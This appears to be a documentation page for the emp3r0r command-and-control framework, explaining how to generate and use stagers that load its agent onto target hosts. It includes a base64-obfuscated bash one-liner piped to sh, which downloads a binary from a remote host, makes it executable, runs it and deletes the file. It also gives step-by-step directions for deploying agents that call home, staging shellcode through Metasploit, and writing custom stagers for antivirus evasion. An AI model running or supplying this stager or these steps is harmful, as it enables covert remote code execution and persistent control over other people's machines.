# Intro

A stager can be a shell command one-liner or a small piece of script code that can be easily executed on a target host. Once it runs, an (obfuscated) agent binary is downloaded and started.

For Linux hosts, a common type of stager looks like this:

```bash
echo 'ZCgpIHsKd2dldCAtcSAiJDEiIC1PLXx8Y3VybCAtZmtzTCAiJDEifHxweXRob24gLWMgImltcG9ydCB1cmxsaWI7dT11cmxsaWIudXJsb3BlbignJHsxfScpO3ByaW50KHUucmVhZCgpKTsifHxweXRob24gLWMgImltcG9ydCB1cmxsaWIucmVxdWVzdDtpbXBvcnQgc3lzO3U9dXJsbGliLnJlcXVlc3QudXJsb3BlbignJDEnKTtzeXMuc3Rkb3V0LmJ1ZmZlci53cml0ZSh1LnJlYWQoKSk7Inx8cGVybCAtZSAidXNlIExXUDo6U2ltcGxlO1wkcmVzcD1nZXQoXCIkezF9XCIpO3ByaW50KFwkcmVzcCk7Igp9CmQgJ2h0dHA6Ly9lbXAzcjByLmptMzMtbmcuY29tOjI1MDQyJz4vdG1wL1p1JiZiYXNlNjQgLWQgPC90bXAvWnU+L3RtcC9adWtXU0VmSlVwR3NBbG5aeE9qQ0lmCmNobW9kICt4IC90bXAvWnVrV1NFZkpVcEdzQWxuWnhPakNJZgovdG1wL1p1a1dTRWZKVXBHc0Fsblp4T2pDSWYKcm0gLWYgL3RtcC9adSo=' | base64 -d | sh
```

# How to Use It

NOTE: Avoid using the built-in simple stager as it might expose your C2 server. A dedicated listener is planned, or you can use Metasploit custom stager to serve the agent shellcode.


1. In the `emp3r0r` console, type `use gen_agent` to build your desired agent binary.

2. Once the agent is generated, type `use stager` to enter the stager module. You will be prompted to select a `type`. Currently, I recommend using `bash`, which downloads and executes the specified agent binary.

3. Here are a few important notes:
   - The stager needs a URL to download the obfuscated agent binary, which is already being served on a random HTTP port.
   - You can create a URL, such as `http://some_domain.com/some_path`, that should reverse-proxy to `http://c2_host:port`. When this URL is requested, the agent binary will be returned.

4. Run the generated shell command or other types of stager on the target host, and wait for the agent to call home.

# emp3r0r in Shellcode

emp3r0r automatically generates shellcode for Windows agent binaries using [donut](https://github.com/TheWover/donut).

## Metasploit Custom Stager

Read [this article](https://medium.com/@nickswink7/red-teaming-tactics-unlocking-the-power-of-custom-staged-payloads-w-metasploit-d3db71567572) to learn how to use Metasploit to stage emp3r0r's agent shellcode.

## Custom Stager

You can also write your own stager as you see fit, for example you can write a C# program that downloads and loads emp3r0r's shellcode. This gives you flexibility in terms of AV evasion.
